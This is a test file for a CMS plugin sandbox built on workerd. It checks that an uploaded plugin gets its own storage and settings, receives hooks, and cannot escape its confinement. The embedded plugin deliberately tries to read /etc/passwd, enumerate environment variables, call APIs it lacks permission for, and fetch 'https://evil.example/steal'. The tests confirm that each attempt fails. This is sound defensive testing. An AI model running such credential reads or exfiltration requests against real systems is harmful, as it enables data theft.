import { noopHooks } from '@shadecms/shade/core'
import { tables } from '@shadecms/shade/db'
import { createTestDatabase, TEST_DATABASE_URL, type TestDatabase } from '@shadecms/shade/db/testing'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { SandboxHost } from './host'

/*
 * The sandbox for real (decision 0034): workerd runs a plugin, which reaches SHADE only through the bridge. The
 * plugin below tries what it may and what it may not.
 */
const CODE = `
import { connect } from 'shade'
export default {
  async fetch(request, env) {
    const shade = connect(env)
    const url = new URL(request.url)
    const reply = (value, status = 200) => new Response(JSON.stringify(value), { status, headers: { 'content-type': 'application/json' } })
    const attempt = async (run) => { try { return { ok: await run() } } catch (error) { return { error: error.code ?? error.message } } }
    if (url.pathname === '/count') {
      const count = ((await shade.storage.get('count')) ?? 0) + 1
      await shade.storage.set('count', count)
      return reply({ count, actor: request.headers.get('x-shade-actor') })
    }
    if (url.pathname === '/settings') return reply(await shade.settings())
    if (url.pathname === '/escape') {
      return reply({
        env: Object.keys(env),
        processEnv: Object.keys(globalThis.process?.env ?? {}),
        require: typeof require,
        // workerd's node:fs is its own virtual file system: the plugin's code, an in-memory /tmp, no server files.
        files: await attempt(async () => (await import('node:fs')).readdirSync('/').sort()),
        passwd: await attempt(async () => (await import('node:fs')).readFileSync('/etc/passwd', 'utf8')),
        content: await attempt(() => shade.content.pages()),
        email: await attempt(() => shade.email.toAdmins('Hi', 'Hello')),
        allowed: await attempt(async () => (await fetch('https://api.example.test/ok')).status),
        other: await attempt(async () => (await fetch('https://evil.example/steal')).status),
        plain: await attempt(async () => (await fetch('http://api.example.test/ok')).status)
      })
    }
    if (url.pathname.startsWith('/__shade/hooks/')) {
      await shade.storage.set('heard', { hook: url.pathname.split('/').pop(), payload: await request.json() })
      return reply({ ok: true })
    }
    return reply({ path: url.pathname }, 404)
  }
}
`

describe.skipIf(!TEST_DATABASE_URL)('the sandbox', () => {
  let test: TestDatabase
  let host: SandboxHost
  const seen: string[] = []

  beforeAll(async () => {
    test = await createTestDatabase()
    await test.db.insert(tables.uploadedPlugins).values({
      name: 'counter',
      version: '1.0.0',
      code: CODE,
      manifest: { format: 1, name: 'counter', version: '1.0.0', description: 'Counts', capabilities: ['network:request'], network: { hosts: ['api.example.test'] }, routes: [], hooks: [], settings: { fields: [{ kind: 'text', name: 'greeting', label: 'Greeting' }], secrets: [] } }
    })
    await test.db.insert(tables.plugins).values({ name: 'counter', enabled: true, settings: { greeting: 'Hallo' } })
    host = new SandboxHost({ db: test.db, hooks: noopHooks } as never, {
      fetch: async (target) => {
        seen.push(String(target))
        return new Response('fine', { status: 200, headers: { 'content-type': 'text/plain' } })
      }
    })
    await host.sync([{ name: 'counter', code: CODE }])
  }, 60_000)
  afterAll(async () => {
    await host?.close()
    await test?.drop()
  })

  const call = (path: string, actor: { id: string, role: string } | null = null) =>
    host.route('counter', { method: 'GET', path, query: {}, headers: {}, actor })

  it('runs the plugin, with its own storage and the editor who called', async () => {
    expect(await (await call('/count')).json()).toEqual({ count: 1, actor: null })
    expect(await (await call('/count', { id: 'u1', role: 'editor' })).json()).toEqual({ count: 2, actor: '{"id":"u1","role":"editor"}' })
    const [stored] = await test.db.select().from(tables.uploadedPluginData)
    expect(stored).toMatchObject({ plugin: 'counter', key: 'count', value: 2 })
  })

  it('gives the plugin its own settings', async () => {
    expect(await (await call('/settings')).json()).toEqual({ greeting: 'Hallo' })
  })

  it('keeps the plugin inside: no environment, no capabilities it was not given, only its own hosts over https', async () => {
    const result = await (await call('/escape')).json()
    expect(result).toMatchObject({
      env: ['SHADE'],
      processEnv: [],
      require: 'undefined',
      content: { error: 'FORBIDDEN' },
      email: { error: 'FORBIDDEN' },
      allowed: { ok: 200 }
    })
    expect(result.files).toEqual({ ok: ['bundle', 'dev', 'tmp'] })
    expect(result.passwd.ok).toBeUndefined()
    expect(result.other.ok ?? result.other.error).toBe(403)
    expect(result.plain.ok ?? result.plain.error).toBe(403)
    expect(seen).toEqual(['https://api.example.test/ok'])
  })

  it('passes hooks to the plugin', async () => {
    await host.hook('counter', 'onPublish', { pageId: 'p1', slug: 'about' })
    const heard = (await test.db.select().from(tables.uploadedPluginData)).find(row => row.key === 'heard')
    expect(heard?.value).toEqual({ hook: 'onPublish', payload: { pageId: 'p1', slug: 'about' } })
  })

  it('stops the plugin when it is no longer on', async () => {
    await host.sync([])
    expect(host.plugins).toEqual([])
    expect((await call('/count')).status).toBe(503)
  })
})
